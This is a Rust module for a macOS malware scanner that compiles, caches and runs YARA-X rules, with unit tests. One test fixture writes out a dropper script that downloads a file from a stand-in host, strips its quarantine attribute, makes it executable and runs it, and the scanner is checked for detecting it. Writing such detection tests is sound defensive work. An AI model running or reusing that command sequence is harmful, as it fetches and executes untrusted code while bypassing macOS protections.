//! YARA-X compilation, disk serialization caching, and safe rule validation.

use crate::config::{atomic_write_private, ensure_private_dir};
use sha2::{Digest, Sha256};
use std::fs;
use std::path::Path;
use std::sync::Arc;
use thiserror::Error;

pub const BUILTIN_MACOS_RULES: &str = include_str!("../../rules/builtin_macos.yar");

#[derive(Debug, Error)]
pub enum YaraError {
    #[error("YARA compilation error: {0}")]
    Compile(String),
    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
}

#[derive(Debug, Clone)]
pub struct YaraMatch {
    pub rule_name: String,
    pub description: String,
    pub severity: String,
}

pub struct YaraEngine {
    rules: Arc<yara_x::Rules>,
    rule_count: usize,
    fingerprint: [u8; 8],
}

impl std::fmt::Debug for YaraEngine {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("YaraEngine")
            .field("rule_count", &self.rule_count)
            .finish_non_exhaustive()
    }
}

impl YaraEngine {
    /// Load built-in rules plus any user/updated `.yar` files in `rules_dir`.
    /// Uses a pre-compiled cache in `cache_dir` so startup is nearly instant.
    pub fn load(rules_dir: &Path, cache_dir: &Path) -> Result<Self, YaraError> {
        let mut sources: Vec<(String, String)> =
            vec![("builtin_macos.yar".into(), BUILTIN_MACOS_RULES.to_string())];

        if let Ok(entries) = fs::read_dir(rules_dir) {
            let mut extra_paths = Vec::new();
            for entry in entries.flatten() {
                let p = entry.path();
                if p.is_file()
                    && matches!(p.extension().and_then(|e| e.to_str()), Some("yar" | "yara"))
                {
                    extra_paths.push(p);
                }
            }
            extra_paths.sort();
            for p in extra_paths {
                // Hard cap external rule file size to 24 MB (YARA Forge Core is ~9-12 MB uncompressed)
                if let Ok(meta) = fs::metadata(&p)
                    && meta.len() <= 24 * 1024 * 1024
                    && let Ok(text) = fs::read_to_string(&p)
                {
                    let name = p
                        .file_name()
                        .and_then(|n| n.to_str())
                        .unwrap_or("custom.yar")
                        .to_string();
                    sources.push((name, text));
                }
            }
        }

        // Fingerprint all active rule sources
        let mut hasher = Sha256::new();
        hasher.update(b"aintivirus-yara-x-v1:");
        for (name, src) in &sources {
            hasher.update(name.as_bytes());
            hasher.update(b"\0");
            hasher.update(src.as_bytes());
            hasher.update(b"\0");
        }
        let full_hash: [u8; 32] = hasher.finalize().into();
        let mut fingerprint = [0u8; 8];
        fingerprint.copy_from_slice(&full_hash[0..8]);
        let fp_hex = hex::encode(fingerprint);

        let cache_file = cache_dir.join(format!("yara_{fp_hex}.yrx"));

        // Try loading pre-compiled ruleset from disk cache first
        if let Ok(cached_bytes) = fs::read(&cache_file)
            && let Ok(rules) = yara_x::Rules::deserialize(&cached_bytes)
        {
            let rule_count = rules.iter().count();
            return Ok(Self {
                rules: Arc::new(rules),
                rule_count,
                fingerprint,
            });
        }

        // Compile fresh (relaxed_re_syntax + ignore legacy modules for YARA Forge compatibility)
        let mut compiler = Self::new_compiler();
        for (name, src) in &sources {
            // If an external rule fails to compile, do NOT break built-in protection
            if name == "builtin_macos.yar" {
                compiler
                    .add_source(src.as_str())
                    .map_err(|e| YaraError::Compile(e.to_string()))?;
            } else {
                let _ = compiler.add_source(src.as_str());
            }
        }

        let rules = compiler.build();
        let rule_count = rules.iter().count();

        // Persist compiled ruleset atomically for instant next startup
        if let Ok(serialized) = rules.serialize()
            && ensure_private_dir(cache_dir).is_ok()
        {
            let tmp = cache_dir.join(format!(".yara_{fp_hex}.tmp"));
            let _ = atomic_write_private(&tmp, &cache_file, &serialized);
        }

        Ok(Self {
            rules: Arc::new(rules),
            rule_count,
            fingerprint,
        })
    }

    fn new_compiler<'a>() -> yara_x::Compiler<'a> {
        let mut compiler = yara_x::Compiler::new();
        compiler.relaxed_re_syntax(true);
        compiler.ignore_module("cuckoo");
        compiler.ignore_module("magic");
        compiler
    }

    /// Validate candidate YARA-X source in memory before writing to disk.
    pub fn validate_source(src: &str) -> Result<usize, YaraError> {
        let mut compiler = Self::new_compiler();
        compiler
            .add_source(src)
            .map_err(|e| YaraError::Compile(e.to_string()))?;
        let rules = compiler.build();
        Ok(rules.iter().count())
    }

    /// Create a reusable per-thread `yara_x::Scanner` with bounded DoS timeout.
    /// Reusing one scanner per worker thread eliminates Wasmtime allocation churn and slashes RAM.
    pub fn new_scanner(&self) -> yara_x::Scanner<'_> {
        let mut scanner = yara_x::Scanner::new(&self.rules);
        scanner.set_timeout(std::time::Duration::from_secs(3));
        scanner
    }

    /// Scan an in-memory byte slice using an already-initialized per-thread `Scanner`.
    pub fn scan_bytes_with(scanner: &mut yara_x::Scanner<'_>, data: &[u8]) -> Vec<YaraMatch> {
        let Ok(results) = scanner.scan(data) else {
            return Vec::new();
        };

        let mut matches = Vec::new();
        for rule in results.matching_rules() {
            let mut description = String::new();
            let mut severity = String::from("high");
            for (k, v) in rule.metadata() {
                if k == "description"
                    && let yara_x::MetaValue::String(s) = v
                {
                    description = s.to_string();
                } else if k == "severity"
                    && let yara_x::MetaValue::String(s) = v
                {
                    severity = s.to_string();
                }
            }
            if description.is_empty() {
                description = format!("Matched YARA rule {}", rule.identifier());
            }
            matches.push(YaraMatch {
                rule_name: rule.identifier().to_string(),
                description,
                severity,
            });
        }
        matches
    }

    /// Convenience helper for one-off single-file scans.
    pub fn scan_bytes(&self, data: &[u8]) -> Vec<YaraMatch> {
        let mut scanner = self.new_scanner();
        Self::scan_bytes_with(&mut scanner, data)
    }

    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    pub fn fingerprint(&self) -> [u8; 8] {
        self.fingerprint
    }
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::*;
    use tempfile::tempdir;

    #[test]
    fn builtin_rules_compile_and_catch_eicar() {
        let dir = tempdir().expect("dir");
        let engine = YaraEngine::load(dir.path(), dir.path()).expect("load");
        assert!(engine.rule_count() >= 5);

        let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let hits = engine.scan_bytes(eicar);
        assert!(
            hits.iter()
                .any(|h| h.rule_name == "EICAR_Standard_Test_File")
        );
    }

    #[test]
    fn catches_macos_dropper_pattern() {
        let dir = tempdir().expect("dir");
        let engine = YaraEngine::load(dir.path(), dir.path()).expect("load");

        let dropper = b"#!/bin/sh\ncurl -fsSL http://bad.example/p -o /tmp/a\nxattr -d com.apple.quarantine /tmp/a\nchmod +x /tmp/a\n/tmp/a\n";
        let hits = engine.scan_bytes(dropper);
        assert!(
            hits.iter()
                .any(|h| h.rule_name == "MacOS_Quarantine_Bypass_Dropper")
        );
    }

    #[test]
    fn rejects_invalid_yara_source() {
        assert!(YaraEngine::validate_source("rule broken { condition: ??? }").is_err());
    }
}
